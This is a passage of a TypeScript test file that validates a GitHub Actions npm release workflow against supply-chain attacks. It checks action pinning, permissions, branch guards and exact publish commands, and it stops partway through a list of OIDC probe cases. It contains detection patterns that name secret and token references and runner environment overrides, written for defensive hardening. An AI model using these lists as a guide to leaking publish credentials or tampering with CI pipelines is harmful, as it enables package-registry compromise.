import { execFile } from 'node:child_process'
import { createHash } from 'node:crypto'
import { chmod, mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises'
import { readFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { ServerResponse } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { delimiter, join, resolve } from 'node:path'
import { isDeepStrictEqual, promisify } from 'node:util'
import { describe, expect, it } from 'vitest'
import { isAlias, isNode, isPair, isScalar, parseAllDocuments, visit } from 'yaml'
import { testBudget } from '../../server/src/test-budget.js'

const execFileAsync = promisify(execFile)
const REPO_ROOT = resolve(import.meta.dirname, '..', '..')
const WORKFLOW_PATH = join(REPO_ROOT, '.github', 'workflows', 'release.yml')
const SERVER_MANIFEST_PATH = join(REPO_ROOT, 'server', 'package.json')
const RELEASE_SCRIPT_PATH = join(REPO_ROOT, 'scripts', 'release.mjs')
const EXPECTED_REPOSITORY_URL = 'git+https://github.com/justintanner/videobook.git'
const EXPECTED_WORKFLOW_SHA256 = '4b464ba761fc3e86ab05ca7271ad853c342582439ada50e75754eb90704786cc'
const EXPECTED_RUN_NAME = 'Release (${{ inputs.mode }})'
const EXPECTED_CONCURRENCY_GROUP = 'release-npm-publish'
const EXPECTED_JOB_TIMEOUT_MINUTES = 60
const EXPECTED_MODE_IF = "inputs.mode == 'dry-run' || inputs.mode == 'publish'"
const EXPECTED_ARTIFACT_NAME = 'videobook-npm-package'
const EXPECTED_ARTIFACT_PATH = '${{ runner.temp }}/pack/videobook-*.tgz'
const EXPECTED_OIDC_STEP_NAME = 'Verify registry package and OIDC token exchange'
const EXPECTED_OIDC_STEP_ID = 'oidc'
const EXPECTED_PUBLISHER_STEP_NAME = 'Require an npm trusted publisher'
const EXPECTED_PUBLISHER_ENV = { OIDC_PUBLISHER: '${{ steps.oidc.outputs.publisher }}' }
const EXPECTED_PUBLISH_STEP_NAME = 'Publish package tarball via npm trusted publishing'
const EXPECTED_REAL_PUBLISH_CMD = 'npm publish "$tarball" --access public --tag latest'
const EXPECTED_DRY_RUN_PUBLISH_CMD = 'npm publish "$tarball" --access public --tag latest --dry-run --force --loglevel=verbose'
const OIDC_REGISTRY_LINE = 'const registry = "https://registry.npmjs.org";'
const OIDC_RETRY_BASE_LINE = 'const retryBaseMs = 2000;'
const SHA_PINNED_ACTION = /^[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+(?:\/[A-Za-z0-9_./-]+)?@[0-9a-f]{40}$/

interface ReviewedAction {
  uses: string
  withKeys: readonly string[]
}

const REVIEWED_ACTIONS = new Map<string, ReviewedAction>([
  ['actions/checkout', { uses: 'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1', withKeys: ['persist-credentials'] }],
  ['actions/setup-node', { uses: 'actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce', withKeys: ['node-version'] }],
  ['actions/upload-artifact', { uses: 'actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9', withKeys: ['name', 'path', 'if-no-files-found'] }],
])
const ALLOWED_WORKFLOW_KEYS = new Set(['name', 'run-name', 'on', 'permissions', 'concurrency', 'jobs'])
const ALLOWED_CONCURRENCY_KEYS = new Set(['group', 'cancel-in-progress'])
const ALLOWED_DISPATCH_KEYS = new Set(['inputs'])
const ALLOWED_DISPATCH_INPUTS = new Set(['mode', 'expect_sha', 'expect_version'])
const ALLOWED_JOB_KEYS = new Set(['name', 'runs-on', 'environment', 'timeout-minutes', 'permissions', 'defaults', 'steps'])
const ALLOWED_JOB_DEFAULTS_KEYS = new Set(['run'])
const ALLOWED_JOB_DEFAULTS_RUN_KEYS = new Set(['shell'])
const ALLOWED_STEP_KEYS = new Set(['name', 'id', 'if', 'env', 'run', 'uses', 'with'])
const SECRET_OR_TOKEN_PATTERN = /\bsecrets\s*(?:\.|\[)|\$\{\{[^}]*\bsecrets\b[^}]*\}\}|\btoJSON\s*\(\s*secrets\s*\)|\bNODE_AUTH_TOKEN\b|\bNPM_TOKEN\b|\bNPM_CONFIG__AUTHTOKEN\b|_authToken|\bregistry-url\b/i
const FORBIDDEN_ENV_KEY_PATTERN = /^npm_config_|^node_auth_token$|^npm_token$|^node_options$|^node_extra_ca_certs$/i
const RUNNER_FILE_COMMAND_PATTERN = /\bGITHUB_(?:ENV|PATH|STATE)\b|::(?:set-env|add-path)\b|\bACTIONS_ALLOW_UNSECURE_COMMANDS\b/
const RUN_ENVIRONMENT_OVERRIDE_PATTERN = /\bNODE_OPTIONS\b|\bNODE_EXTRA_CA_CERTS\b|\bnpm_config_\w+|\.npmrc\b|\bnpm\s+config\b/i
const PACKAGE_MANAGERS = new Set(['npm', 'pnpm', 'yarn', 'npx', 'corepack'])
const PUBLISH_SUBCOMMANDS = new Set(['pu', 'pub', 'publ', 'publi', 'publish', 'stag', 'stage'])
const ALLOWED_PERMISSIONS: Record<string, readonly string[]> = {
  contents: ['none', 'read'],
  'id-token': ['none', 'write'],
}

type YamlValue = string | number | boolean | null | YamlValue[] | YamlObject
interface YamlObject {
  [key: string]: YamlValue
}

interface ScalarText {
  path: string
  text: string
}

function isYamlObject(value: YamlValue | undefined): value is YamlObject {
  return typeof value === 'object' && value !== null && !Array.isArray(value)
}

function unexpectedKeys(value: YamlObject, allowed: ReadonlySet<string>): string[] {
  return Object.keys(value).filter((key) => !allowed.has(key))
}

function parseWorkflowYaml(source: string): { doc: YamlObject | null; errors: string[] } {
  const errors: string[] = []
  const docs = parseAllDocuments(source, {
    version: '1.2',
    strict: true,
    uniqueKeys: true,
    merge: false,
  })
  if (docs.length !== 1) {
    errors.push(`yaml: expected exactly one YAML document, got ${docs.length}`)
    return { doc: null, errors }
  }
  const [document] = docs
  for (const err of document.errors) {
    errors.push(`yaml: ${err.message}`)
  }
  for (const warn of document.warnings) {
    errors.push(`yaml: ${warn.message}`)
  }
  visit(document, {
    Node(_key, node) {
      if (isAlias(node)) {
        errors.push('yaml: aliases are forbidden in release workflow')
      }
      if (isNode(node) && 'anchor' in node && typeof node.anchor === 'string' && node.anchor.length > 0) {
        errors.push(`yaml: anchor "&${node.anchor}" is forbidden in release workflow`)
      }
    },
    Pair(_key, pair) {
      if (isPair(pair) && isScalar(pair.key) && pair.key.value === '<<') {
        errors.push('yaml: merge keys ("<<") are forbidden in release workflow')
      }
    },
  })
  if (errors.length > 0) return { doc: null, errors }
  const parsed = document.toJS() as YamlValue
  if (!isYamlObject(parsed)) {
    return { doc: null, errors: ['yaml: workflow root must be a YAML mapping'] }
  }
  return { doc: parsed, errors: [] }
}

function stripShellComment(line: string): string {
  let quote: '"' | "'" | null = null
  for (let i = 0; i < line.length; i += 1) {
    const ch = line[i]
    if (quote) {
      if (ch === '\\' && quote === '"') {
        i += 1
        continue
      }
      if (ch === quote) quote = null
      continue
    }
    if (ch === '"' || ch === "'") {
      quote = ch
      continue
    }
    if (ch === '#' && (i === 0 || /\s/.test(line[i - 1]))) {
      return line.slice(0, i).trim()
    }
  }
  return line.trim()
}

function uncommentedLines(script: string): string[] {
  return script
    .replaceAll('\r\n', '\n')
    .split('\n')
    .map(stripShellComment)
    .filter((line) => line.length > 0)
}

function shellWords(segment: string): string[] {
  return segment
    .split(/\s+/)
    .map((word) => word.replace(/["'\\]/g, '').replace(/^[^A-Za-z0-9_./@=-]+|[^A-Za-z0-9_./@=-]+$/g, ''))
    .filter((word) => word.length > 0)
}

function invokesPublish(segment: string): boolean {
  const words = shellWords(segment)
  const managerIdx = words.findIndex((word) => PACKAGE_MANAGERS.has(word.split('/').at(-1) ?? ''))
  return managerIdx !== -1 && words.slice(managerIdx + 1).some((word) => PUBLISH_SUBCOMMANDS.has(word))
}

function publishCallLines(text: string): string[] {
  return text
    .replaceAll('\r\n', '\n')
    .replaceAll('\\\n', ' ')
    .split('\n')
    .filter((line) => line.split(/\$\(|[;&|()`]/).some(invokesPublish))
    .map((line) => line.trim())
}

function collectScalarText(value: YamlValue | undefined, path: string, out: ScalarText[]): void {
  if (typeof value === 'string') {
    out.push({ path, text: value })
    return
  }
  if (Array.isArray(value)) {
    value.forEach((item, idx) => collectScalarText(item, `${path}[${idx}]`, out))
    return
  }
  if (!isYamlObject(value)) return
  for (const [key, item] of Object.entries(value)) {
    collectScalarText(item, path ? `${path}.${key}` : key, out)
  }
}

function validateEnvMap(env: YamlValue | undefined, location: string, violations: string[]): void {
  if (env === undefined) return
  if (!isYamlObject(env)) {
    violations.push(`${location}: env must be a mapping`)
    return
  }
  for (const [key, value] of Object.entries(env)) {
    if (FORBIDDEN_ENV_KEY_PATTERN.test(key)) {
      violations.push(`${location}: forbidden env override "${key}"`)
    }
    if (typeof value === 'string' && SECRET_OR_TOKEN_PATTERN.test(value)) {
      violations.push(`${location}: forbidden secret or token expression in env "${key}"`)
    }
  }
}

function checkPermissions(
  permissions: YamlValue | undefined,
  location: string,
  requireExactJobGrant: boolean,
  violations: string[],
): void {
  if (permissions === undefined) {
    violations.push(`${location}: permissions must be declared explicitly`)
    return
  }
  if (!isYamlObject(permissions)) {
    violations.push(`${location}: permissions must be a mapping, not "${String(permissions)}"`)
    return
  }
  for (const [scope, level] of Object.entries(permissions)) {
    const allowed = ALLOWED_PERMISSIONS[scope]
    if (!allowed || typeof level !== 'string' || !allowed.includes(level)) {
      violations.push(`${location}: permission "${scope}: ${String(level)}" exceeds contents: read and id-token: write`)
    }
  }
  if (requireExactJobGrant) {
    if (permissions.contents !== 'read') {
      violations.push(`${location}: contents permission must be "read"`)
    }
    if (permissions['id-token'] !== 'write') {
      violations.push(`${location}: id-token permission must be "write"`)
    }
  }
}

function validateTrigger(onField: YamlValue | undefined, violations: string[]): void {
  if (!isYamlObject(onField)) {
    violations.push('trigger: "on" must be a mapping containing only workflow_dispatch')
    return
  }
  const triggers = Object.keys(onField)
  if (triggers.length !== 1 || triggers[0] !== 'workflow_dispatch') {
    violations.push(`trigger: expected only workflow_dispatch, got [${triggers.join(', ')}]`)
    return
  }
  const dispatch = onField.workflow_dispatch
  if (!isYamlObject(dispatch) || !isYamlObject(dispatch.inputs)) {
    violations.push('trigger: workflow_dispatch must declare inputs')
    return
  }
  for (const key of unexpectedKeys(dispatch, ALLOWED_DISPATCH_KEYS)) {
    violations.push(`trigger: workflow_dispatch key "${key}" is not allowed`)
  }
  for (const key of unexpectedKeys(dispatch.inputs, ALLOWED_DISPATCH_INPUTS)) {
    violations.push(`trigger: input "${key}" is not allowed`)
  }
  const mode = dispatch.inputs.mode
  if (!isYamlObject(mode) || mode.type !== 'choice' || mode.required !== true || mode.default !== 'preflight') {
    violations.push('trigger: inputs.mode must be a required choice defaulting to preflight')
  } else if (
    !Array.isArray(mode.options)
    || mode.options.join(',') !== 'preflight,dry-run,publish'
  ) {
    violations.push('trigger: inputs.mode options must be preflight, dry-run, publish')
  }
  for (const name of ['expect_sha', 'expect_version'] as const) {
    const input = dispatch.inputs[name]
    if (!isYamlObject(input) || input.type !== 'string' || input.required !== false) {
      violations.push(`trigger: inputs.${name} must be an optional string input`)
    }
  }
}

function validateConcurrency(concurrency: YamlValue | undefined, violations: string[]): void {
  if (!isYamlObject(concurrency) || typeof concurrency.group !== 'string' || concurrency.group.trim() === '') {
    violations.push('concurrency: top-level concurrency group is required')
    return
  }
  for (const key of unexpectedKeys(concurrency, ALLOWED_CONCURRENCY_KEYS)) {
    violations.push(`concurrency: key "${key}" is not allowed`)
  }
  if (concurrency.group !== EXPECTED_CONCURRENCY_GROUP) {
    violations.push(`concurrency: group must be "${EXPECTED_CONCURRENCY_GROUP}" so every release run shares one queue, got "${concurrency.group}"`)
  }
  if (concurrency['cancel-in-progress'] !== false) {
    violations.push('concurrency: cancel-in-progress must be false so publish runs never cancel each other')
  }
}

function validateJobShape(jobName: string, job: YamlObject, violations: string[]): void {
  for (const key of unexpectedKeys(job, ALLOWED_JOB_KEYS)) {
    violations.push(`job ${jobName}: key "${key}" is not allowed`)
  }
  if ('uses' in job) {
    violations.push(`job ${jobName}: publish must sit in release.yml, not a reusable workflow`)
  }
  if ('continue-on-error' in job) {
    violations.push(`job ${jobName}: continue-on-error is forbidden`)
  }
  if (job.if !== undefined) {
    violations.push(`job ${jobName}: job-level if is forbidden`)
  }
  if (job['runs-on'] !== 'ubuntu-24.04') {
    violations.push(`job ${jobName}: runs-on must be ubuntu-24.04`)
  }
  if (job['timeout-minutes'] !== EXPECTED_JOB_TIMEOUT_MINUTES) {
    violations.push(`job ${jobName}: timeout-minutes must be ${EXPECTED_JOB_TIMEOUT_MINUTES}`)
  }
  const envName = typeof job.environment === 'string'
    ? job.environment
    : isYamlObject(job.environment) && typeof job.environment.name === 'string'
      ? job.environment.name
      : null
  if (envName !== 'npm-publish') {
    violations.push(`job ${jobName}: environment must be npm-publish, got ${String(envName)}`)
  }
  if (!isYamlObject(job.defaults) || !isYamlObject(job.defaults.run) || job.defaults.run.shell !== 'bash') {
    violations.push(`job ${jobName}: defaults.run.shell must be bash`)
  } else {
    for (const key of unexpectedKeys(job.defaults, ALLOWED_JOB_DEFAULTS_KEYS)) {
      violations.push(`job ${jobName}: defaults key "${key}" is not allowed`)
    }
    for (const key of unexpectedKeys(job.defaults.run, ALLOWED_JOB_DEFAULTS_RUN_KEYS)) {
      violations.push(`job ${jobName}: defaults.run key "${key}" is not allowed`)
    }
  }
  validateEnvMap(job.env, `job ${jobName}`, violations)
}

function actionSlug(uses: string): string {
  return uses.split('@')[0].toLowerCase()
}

function validateActionStep(step: YamlObject, stepIndex: number, violations: string[]): void {
  if (typeof step.uses !== 'string') {
    if (step.with !== undefined) {
      violations.push(`step[${stepIndex}]: with is allowed only on an action step`)
    }
    return
  }
  if (!SHA_PINNED_ACTION.test(step.uses)) {
    violations.push(`step[${stepIndex}]: action "${step.uses}" must be pinned to a 40-char commit SHA`)
  }
  const slug = actionSlug(step.uses)
  if (slug === 'actions/cache') {
    violations.push(`step[${stepIndex}]: dependency cache action is forbidden`)
    return
  }
  const reviewed = REVIEWED_ACTIONS.get(slug)
  if (!reviewed) {
    violations.push(`step[${stepIndex}]: unapproved action "${step.uses}" is forbidden`)
    return
  }
  if (step.uses !== reviewed.uses) {
    violations.push(`step[${stepIndex}]: action "${step.uses}" must be pinned to the reviewed commit "${reviewed.uses}"`)
  }
  if (step.with !== undefined && !isYamlObject(step.with)) {
    violations.push(`step[${stepIndex}]: with must be a mapping`)
  }
  const withConfig = isYamlObject(step.with) ? step.with : {}
  for (const key of Object.keys(withConfig).filter((candidate) => !reviewed.withKeys.includes(candidate))) {
    violations.push(`step[${stepIndex}]: ${slug} with key "${key}" is not allowed`)
  }
  if (slug === 'actions/checkout') {
    if (withConfig['persist-credentials'] !== false) {
      violations.push(`step[${stepIndex}]: actions/checkout must set persist-credentials: false`)
    }
    for (const forbidden of ['ref', 'repository', 'token'] as const) {
      if (forbidden in withConfig) {
        violations.push(`step[${stepIndex}]: actions/checkout must not set "${forbidden}"`)
      }
    }
    return
  }
  if (slug === 'actions/setup-node') {
    if (String(withConfig['node-version']) !== '24') {
      violations.push(`step[${stepIndex}]: setup-node must use node-version 24`)
    }
    for (const forbidden of ['cache', 'cache-dependency-path', 'registry-url', 'token'] as const) {
      if (forbidden in withConfig) {
        violations.push(`step[${stepIndex}]: setup-node must not set "${forbidden}"`)
      }
    }
    return
  }
  if (withConfig.name !== EXPECTED_ARTIFACT_NAME) {
    violations.push(`step[${stepIndex}]: upload-artifact name must be "${EXPECTED_ARTIFACT_NAME}"`)
  }
  if (withConfig.path !== EXPECTED_ARTIFACT_PATH) {
    violations.push(`step[${stepIndex}]: upload-artifact path must be "${EXPECTED_ARTIFACT_PATH}"`)
  }
  if (withConfig['if-no-files-found'] !== 'error') {
    violations.push(`step[${stepIndex}]: upload-artifact must set if-no-files-found: error`)
  }
}

function validateStep(step: YamlValue, stepIndex: number, violations: string[]): void {
  if (!isYamlObject(step)) {
    violations.push(`step[${stepIndex}]: step must be a mapping`)
    return
  }
  for (const key of unexpectedKeys(step, ALLOWED_STEP_KEYS)) {
    violations.push(`step[${stepIndex}]: key "${key}" is not allowed`)
  }
  if ((typeof step.run === 'string') === (typeof step.uses === 'string')) {
    violations.push(`step[${stepIndex}]: step must set exactly one of run or uses`)
  }
  if ('continue-on-error' in step) {
    violations.push(`step[${stepIndex}]: continue-on-error is forbidden`)
  }
  if (step.shell !== undefined && step.shell !== 'bash') {
    violations.push(`step[${stepIndex}]: shell override "${String(step.shell)}" is forbidden`)
  }
  validateEnvMap(step.env, `step[${stepIndex}]`, violations)
  validateActionStep(step, stepIndex, violations)
  if (typeof step.run !== 'string') return
  if (step.run.includes('${{')) {
    violations.push(`step[${stepIndex}]: run script must not interpolate \${{ }} directly; pass values via env`)
  }
  const override = RUN_ENVIRONMENT_OVERRIDE_PATTERN.exec(step.run)
  if (override) {
    violations.push(`step[${stepIndex}]: run script must not set or name "${override[0]}"`)
  }
}

function validatePublishStepScript(script: string, stepIndex: number, violations: string[]): void {
  const calls = publishCallLines(script)
  if (!isDeepStrictEqual(calls, [EXPECTED_REAL_PUBLISH_CMD, EXPECTED_DRY_RUN_PUBLISH_CMD])) {
    violations.push(`step[${stepIndex}]: publish step must contain exactly one real publish command and one dry-run publish command and no other publish or stage call, got ${JSON.stringify(calls)}`)
  }

  const lines = uncommentedLines(script)
  const ifPublishIdx = lines.indexOf('if [ "$INPUT_MODE" = "publish" ]; then')
  const elifDryRunIdx = lines.indexOf('elif [ "$INPUT_MODE" = "dry-run" ]; then')
  const elseIdx = lines.indexOf('else')

  if (ifPublishIdx === -1 || elifDryRunIdx === -1 || elseIdx === -1 || !(ifPublishIdx < elifDryRunIdx && elifDryRunIdx < elseIdx)) {
    violations.push(`step[${stepIndex}]: publish step must branch strictly on INPUT_MODE publish vs dry-run`)
    return
  }

  const realPublishCommands = lines.slice(ifPublishIdx + 1, elifDryRunIdx).filter((line) => publishCallLines(line).length > 0)
  if (realPublishCommands.some((line) => /(?:^|\s)(?:--force|-f)(?:\s|$)/.test(line))) {
    violations.push(`step[${stepIndex}]: real publish command must never pass --force`)
  }
  if (realPublishCommands.length !== 1 || realPublishCommands[0] !== EXPECTED_REAL_PUBLISH_CMD) {
    violations.push(`step[${stepIndex}]: real publish branch must run exactly "${EXPECTED_REAL_PUBLISH_CMD}"`)
  }

  const dryRunPublishCommands = lines.slice(elifDryRunIdx + 1, elseIdx).filter((line) => publishCallLines(line).length > 0)
  if (dryRunPublishCommands.length !== 1 || dryRunPublishCommands[0] !== EXPECTED_DRY_RUN_PUBLISH_CMD) {
    violations.push(`step[${stepIndex}]: dry-run branch must run exactly "${EXPECTED_DRY_RUN_PUBLISH_CMD}"`)
  }
}

function validatePublishCallPlacement(doc: YamlObject, jobName: string, publishIdx: number, violations: string[]): void {
  const texts: ScalarText[] = []
  collectScalarText(doc, '', texts)
  const publishRunPath = publishIdx === -1 ? null : `jobs.${jobName}.steps[${publishIdx}].run`
  for (const { path, text } of texts) {
    if (path === publishRunPath) continue
    for (const line of publishCallLines(text)) {
      violations.push(`publish: npm, pnpm or yarn publish or stage call outside the publish step at ${path}: "${line}"`)
    }
  }
}

function stepIndicesWhere(steps: YamlObject[], predicate: (step: YamlObject) => boolean): number[] {
  return steps.map((step, idx) => (predicate(step) ? idx : -1)).filter((idx) => idx !== -1)
}

function validateTrustedPublisherSteps(steps: YamlObject[], oidcIdx: number, violations: string[]): number {
  const oidcStep = oidcIdx === -1 ? undefined : steps[oidcIdx]
  if (oidcStep && oidcStep.id !== EXPECTED_OIDC_STEP_ID) {
    violations.push(`preflight: the OIDC step must have id "${EXPECTED_OIDC_STEP_ID}"`)
  }
  for (const idx of stepIndicesWhere(steps, (step) => typeof step.run === 'string' && step.run.includes('GITHUB_OUTPUT'))) {
    if (idx !== oidcIdx) violations.push(`step[${idx}]: only the OIDC step may write step outputs`)
  }
  const publisherIndices = stepIndicesWhere(steps, (step) => step.name === EXPECTED_PUBLISHER_STEP_NAME)
  if (publisherIndices.length !== 1) {
    violations.push(`trusted-publisher: expected exactly one step named "${EXPECTED_PUBLISHER_STEP_NAME}", got ${publisherIndices.length}`)
    return -1
  }
  const [publisherIdx] = publisherIndices
  const publisherStep = steps[publisherIdx]
  if (oidcIdx !== -1 && publisherIdx !== oidcIdx + 1) {
    violations.push('trusted-publisher: the trusted publisher step must directly follow the OIDC step')
  }
  if (publisherStep.if !== undefined) {
    violations.push(`step[${publisherIdx}]: guard step must not set if`)
  }
  if (!isDeepStrictEqual(publisherStep.env, EXPECTED_PUBLISHER_ENV)) {
    violations.push(`trusted-publisher: env must be exactly OIDC_PUBLISHER: ${EXPECTED_PUBLISHER_ENV.OIDC_PUBLISHER}`)
  }
  if (
    typeof publisherStep.run !== 'string'
    || !publisherStep.run.includes('if [ "$OIDC_PUBLISHER" != "present" ]; then')
    || !/\bexit\s+1\b/.test(publisherStep.run)
  ) {
    violations.push('trusted-publisher: the step must fail unless the OIDC step reported publisher=present')
  }
  return publisherIdx
}

function validateReleaseWorkflow(source: string): string[] {
  const violations: string[] = []
  const secretMatch = SECRET_OR_TOKEN_PATTERN.exec(source)
  if (secretMatch) {
    violations.push(`secrets: forbidden reference "${secretMatch[0]}" found in workflow`)
  }
  const runnerFileMatch = RUNNER_FILE_COMMAND_PATTERN.exec(source)
  if (runnerFileMatch) {
    violations.push(`runner: "${runnerFileMatch[0]}" would let one step change the environment or PATH of later steps`)
  }

  const { doc, errors } = parseWorkflowYaml(source)
  if (!doc || errors.length > 0) {
    return [...violations, ...errors]
  }

  for (const key of unexpectedKeys(doc, ALLOWED_WORKFLOW_KEYS)) {
    violations.push(`workflow: key "${key}" is not allowed`)
  }
  if (doc['run-name'] !== EXPECTED_RUN_NAME) {
    violations.push(`run-name: expected "${EXPECTED_RUN_NAME}", got "${String(doc['run-name'])}"`)
  }

  validateTrigger(doc.on, violations)
  validateEnvMap(doc.env, 'workflow', violations)

  if (isYamlObject(doc.defaults) && isYamlObject(doc.defaults.run) && doc.defaults.run.shell !== 'bash') {
    violations.push(`workflow: defaults.run.shell must be bash, got "${String(doc.defaults.run.shell)}"`)
  }

  validateConcurrency(doc.concurrency, violations)
  checkPermissions(doc.permissions, 'workflow', false, violations)

  if (!isYamlObject(doc.jobs)) {
    violations.push('jobs: workflow must declare jobs')
    return violations
  }
  const jobEntries = Object.entries(doc.jobs)
  if (jobEntries.length !== 1) {
    violations.push(`jobs: expected exactly one job, got ${jobEntries.length}`)
    return violations
  }
  const [jobName, job] = jobEntries[0]
  if (!isYamlObject(job)) {
    violations.push(`job ${jobName}: job must be a mapping`)
    return violations
  }
  validateJobShape(jobName, job, violations)

  const effectivePermissions = job.permissions !== undefined ? job.permissions : doc.permissions
  checkPermissions(effectivePermissions, `job ${jobName}`, true, violations)

  if (!Array.isArray(job.steps) || job.steps.length === 0) {
    violations.push(`job ${jobName}: steps must be a non-empty list`)
    return violations
  }

  const firstStep = job.steps[0]
  const refEnvEntry = isYamlObject(firstStep) && isYamlObject(firstStep.env)
    ? Object.entries(firstStep.env).find(([, value]) => value === '${{ github.ref }}')
    : undefined
  const refVar = refEnvEntry?.[0]
  const guardPattern = refVar
    ? new RegExp(`\\[\\s*"\\$${refVar}"\\s*!=\\s*"refs/heads/stable"\\s*\\]`)
    : null
  if (
    !isYamlObject(firstStep)
    || typeof firstStep.run !== 'string'
    || typeof firstStep.uses === 'string'
    || firstStep.if !== undefined
    || 'continue-on-error' in firstStep
    || (firstStep.shell !== undefined && firstStep.shell !== 'bash')
    || !guardPattern
    || !guardPattern.test(firstStep.run)
    || !/\bexit\s+1\b/.test(firstStep.run)
  ) {
    violations.push('branch-guard: first step must unconditionally fail unless github.ref is refs/heads/stable')
  }

  job.steps.forEach((step, idx) => validateStep(step, idx, violations))

  const stepObjects = job.steps.filter(isYamlObject)

  const validateInputsIdx = stepObjects.findIndex(
    (step) => typeof step.run === 'string'
      && isYamlObject(step.env)
      && step.env.INPUT_MODE === '${{ inputs.mode }}'
      && step.env.ACTUAL_SHA === '${{ github.sha }}'
      && step.run.includes('INPUT_EXPECT_SHA'),
  )
  if (validateInputsIdx !== 1) {
    violations.push('input-guard: second step must validate dispatch inputs and SHA match')
  } else if (stepObjects[validateInputsIdx].if !== undefined) {
    violations.push(`step[${validateInputsIdx}]: guard step must not set if`)
  }

  const checkoutIndices = stepIndicesWhere(stepObjects, (step) => typeof step.uses === 'string' && actionSlug(step.uses) === 'actions/checkout')
  if (checkoutIndices.length !== 1) {
    violations.push(`checkout: expected exactly one actions/checkout step, got ${checkoutIndices.length}`)
  } else {
    if (validateInputsIdx !== -1 && checkoutIndices[0] <= validateInputsIdx) {
      violations.push('order: actions/checkout must run after branch and input guards')
    }
    if (stepObjects[checkoutIndices[0]].if !== undefined) {
      violations.push(`step[${checkoutIndices[0]}]: checkout step must not set if`)
    }
  }

  const setupNodeIndices = stepIndicesWhere(stepObjects, (step) => typeof step.uses === 'string' && actionSlug(step.uses) === 'actions/setup-node')
  if (setupNodeIndices.length !== 1) {
    violations.push(`node: expected exactly one actions/setup-node step, got ${setupNodeIndices.length}`)
  } else if (stepObjects[setupNodeIndices[0]].if !== undefined) {
    violations.push(`step[${setupNodeIndices[0]}]: setup-node step must not set if`)
  }

  const npmVersionIdx = stepObjects.findIndex(
    (step) => typeof step.run === 'string' && step.run.includes('npm --version') && step.run.includes('11.5.1'),
  )
  if (npmVersionIdx === -1) {
    violations.push('npm: workflow must assert npm >= 11.5.1')
  } else if (stepObjects[npmVersionIdx].if !== undefined) {
    violations.push(`step[${npmVersionIdx}]: guard step must not set if`)
  }

  const oidcIdx = stepObjects.findIndex(
    (step) => typeof step.run === 'string' && step.run.includes('/-/npm/v1/oidc/token/exchange/package/'),
  )
  const oidcStep = oidcIdx === -1 ? undefined : stepObjects[oidcIdx]
  if (
    !oidcStep
    || oidcStep.name !== EXPECTED_OIDC_STEP_NAME
    || typeof oidcStep.run !== 'string'
    || !oidcStep.run.includes('npm:registry.npmjs.org')
    || !oidcStep.run.includes('201')
  ) {
    violations.push('preflight: workflow must verify registry presence and OIDC token exchange HTTP 201')
  } else if (oidcStep.if !== undefined) {
    violations.push(`step[${oidcIdx}]: guard step must not set if`)
  }
  const publisherIdx = validateTrustedPublisherSteps(stepObjects, oidcIdx, violations)

  const packIdx = stepObjects.findIndex(
    (step) => typeof step.run === 'string' && step.run.includes('npm run test:pack-install -- --npm12 --artifact-dir'),
  )
  const uploadIndices = stepIndicesWhere(stepObjects, (step) => typeof step.uses === 'string' && actionSlug(step.uses) === 'actions/upload-artifact')
  const uploadIdx = uploadIndices.length === 1 ? uploadIndices[0] : -1
  const publishCallIndices = stepIndicesWhere(stepObjects, (step) => typeof step.run === 'string' && publishCallLines(step.run).length > 0)
  const namedPublishIndices = stepIndicesWhere(stepObjects, (step) => step.name === EXPECTED_PUBLISH_STEP_NAME)
  const publishIdx = namedPublishIndices.length === 1 ? namedPublishIndices[0] : -1

  if (packIdx === -1) violations.push('pack: workflow must run test:pack-install -- --npm12 --artifact-dir')
  if (uploadIndices.length !== 1) violations.push(`artifact: expected exactly one upload-artifact step, got ${uploadIndices.length}`)
  if (publishCallIndices.length !== 1) {
    violations.push(`publish: expected exactly one npm publish step, got ${publishCallIndices.length}`)
  }
  if (publishIdx === -1) {
    violations.push(`publish: expected exactly one step named "${EXPECTED_PUBLISH_STEP_NAME}", got ${namedPublishIndices.length}`)
  } else {
    validatePublishStepScript(String(stepObjects[publishIdx].run), publishIdx, violations)
  }
  validatePublishCallPlacement(doc, jobName, publishIdx, violations)

  if (oidcIdx !== -1 && packIdx !== -1 && oidcIdx >= packIdx) {
    violations.push('order: OIDC check must run before pack-install')
  }
  if (oidcIdx !== -1 && publishIdx !== -1 && oidcIdx >= publishIdx) {
    violations.push('order: OIDC check must run before npm publish')
  }
  if (packIdx !== -1 && uploadIdx !== -1 && packIdx >= uploadIdx) {
    violations.push('order: pack-install gate must run before artifact upload')
  }
  if (uploadIdx !== -1 && publishIdx !== -1 && uploadIdx >= publishIdx) {
    violations.push('order: artifact upload must run before npm publish')
  }
  if (packIdx !== -1 && publishIdx !== -1 && packIdx >= publishIdx) {
    violations.push('order: pack-install gate must run before npm publish')
  }

  for (const idx of [packIdx, uploadIdx, publishIdx]) {
    if (idx !== -1 && stepObjects[idx].if !== EXPECTED_MODE_IF) {
      violations.push(`step[${idx}]: build/pack/upload/publish step must be gated to dry-run or publish`)
    }
  }
  if (oidcIdx !== -1) {
    for (let idx = Math.max(oidcIdx, publisherIdx) + 1; idx < stepObjects.length; idx += 1) {
      if (stepObjects[idx].if !== EXPECTED_MODE_IF) {
        violations.push(`step[${idx}]: post-preflight step must be gated to dry-run or publish`)
      }
    }
  }

  return violations
}

type FakeReply = number | 'drop'
type FakeRoute = 'registry' | 'identity' | 'exchange'

interface FakeOidcScenario {
  registry?: readonly FakeReply[]
  identity?: readonly FakeReply[]
  exchange: readonly FakeReply[]
  exchangeBody?: Record<string, string>
}

interface FakeOidcServer {
  url: string
  calls: Record<FakeRoute, number>
  close: () => Promise<void>
}

interface OidcProbeCase {
  label: string
  scenario: FakeOidcScenario
  passes: boolean
  publisher: 'present' | 'missing' | null
  exchangeCalls?: number
}

const OIDC_PROBE_CASES: readonly OidcProbeCase[] = [
  { label: 'exchange HTTP 201', scenario: { exchange: [201] }, passes: true, publisher: 'present', exchangeCalls: 1 },
  { label: 'exchange HTTP 404', scenario: { exchange: [404] }, passes: true, publisher: 'missing', exchangeCalls: 1 },
  { label: 'exchange HTTP 401', scenario: { exchange: [401] }, passes: true, publisher: 'missing', exchangeCalls: 1 },
  { label: 'exchange HTTP 403', scenario: { exchange: [403] }, passes: true, publisher: 'missing', exchangeCalls: 1 },
